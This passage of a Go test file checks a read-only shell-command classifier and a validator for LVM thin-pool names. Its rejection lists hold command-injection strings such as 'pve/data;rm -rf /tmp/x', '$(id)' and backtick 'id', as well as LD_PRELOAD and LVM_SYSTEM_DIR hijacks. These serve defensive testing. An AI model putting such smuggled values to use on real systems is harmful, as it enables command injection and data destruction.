		"for d in /var/log /tmp; do\n  du -sh \"$d\" 2>/dev/null\ndone | sort -h | tail -n 5", `ls /x >/dev/null 2>&1 || echo "no: $?"`,
		`for f in /var/log/*.log; do tail -n 1 "$f"; done`, `echo "${x:-none}" "${x%/*}"`, `TZ=UTC; date`, `LANG=C; ls`,
		`command -v zpool &>/dev/null && echo yes`, `ls /x &>/dev/null; echo $?`, `if ls /x &>/dev/null 2>&1; then echo y; fi`, `echo "$(</proc/uptime)"`, `read -r l < /proc/uptime; echo "$l"`, `f=/proc/uptime; read -r l < "$f"; echo "$l"`,
	} {
		if !ReadOnly(cmd) {
			t.Errorf("应判为只读：%s", cmd)
		}
	}
}

func TestReadOnlyLVSThinPoolProbe(t *testing.T) {
	for _, cmd := range []string{
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- _vg0/thin_pool-1.0+a`,
		`/sbin/lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`/usr/sbin/lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`pct exec 100 -- lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`pct exec 100 -- sh -c 'lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data'`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data 2>/dev/null`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data | head -1`,
	} {
		if !ReadOnly(cmd) {
			t.Errorf("固定 lvs 探针应判为只读：%s", cmd)
		}
	}

	for _, cmd := range []string{
		// 改配置与查询扩展选项
		`lvs`,
		`lvs --config 'global{}' --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`lvs --profile default --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`lvs --devicesfile /tmp/devs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`lvs --select 'lv_name=data' --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		// 换列、选项顺序、缩写、额外选项、缺 --、多目标
		`lvs --noheadings -o lv_name,data_percent -- pve/data`,
		`lvs --noheadings -o data_percent,metadata_percent -- pve/data`,
		`lvs -o lv_attr,data_percent,metadata_percent --noheadings -- pve/data`,
		`lvs --nohead -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`lvs --noheadings --readonly -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`lvs --noheadings --nosuffix -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent pve/data`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data pve/other`,
		// 动态变量与通配目标
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- $pool`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- "$POOL"`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- "pve/$lv"`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/*`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/dat?`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/[d]ata`,
		// 环境变量前缀（由统一赋值检查拦截）
		`LVM_SYSTEM_DIR=/tmp/evil lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`LD_PRELOAD=/tmp/x.so lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`pct exec 100 -- sh -c 'LVM_SYSTEM_DIR=/tmp/evil lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data'`,
		`LVM_SYSTEM_DIR=/tmp/evil pct exec 100 -- lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`pct exec 100 -- LVM_SYSTEM_DIR=/tmp/evil lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		// 非系统路径与写重定向
		`./lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`/tmp/lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`/opt/lvm/lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data > /tmp/out`,
		// pct exec 套壳反例
		`pct exec 100 -- lvs -a`,
		`pct exec 100 -- lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data pve/other`,
		`pct exec 100 -- sh -c 'lvs -a'`,
		// 非法或注入型 VG/LV 目标
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- -pve/data`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/-data`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- ./data`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- ../data`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/.`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/..`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data/extra`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- /pve/data`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- pve/data;rm -rf /tmp/x`,
		`lvs --noheadings -o lv_attr,data_percent,metadata_percent -- 'pve/data;id'`,
	} {
		if ReadOnly(cmd) {
			t.Errorf("非固定 lvs 探针不应判为只读：%s", cmd)
		}
	}
}

func TestValidThinPoolAndProbeCommand(t *testing.T) {
	for _, good := range []string{"pve/data", "vg0/thin_pool", "_vg/_lv-1.0+a", "VG_1/LV.2-3+4"} {
		if !ValidThinPool(good) {
			t.Errorf("应为合法 VG/LV：%q", good)
		}
		cmd, ok := ThinPoolProbeCommand(good)
		if !ok || !ReadOnly(cmd) {
			t.Errorf("构造的探针应可通过 ReadOnly：%q -> %q (%t)", good, cmd, ok)
		}
	}
	for _, bad := range []string{
		"", "pve", "pve/", "/data", "pve/data/sub", "/pve/data",
		"-pve/data", "pve/-data", ".pve/data", "pve/.data", "./data", "../data", "pve/.", "pve/..", "+pve/data", "pve/+data",
		"pve/data;id", "pve/data && id", "pve/data$(id)", "pve/data`id`", "pve/data|cat", "pve/data\nid", "pve/data*", "pve/数据",
	} {
		if ValidThinPool(bad) {
			t.Errorf("应拒绝非法 VG/LV：%q", bad)
		}
		if _, ok := ThinPoolProbeCommand(bad); ok {
			t.Errorf("非法 VG/LV 不应构造探针：%q", bad)
		}
	}
}
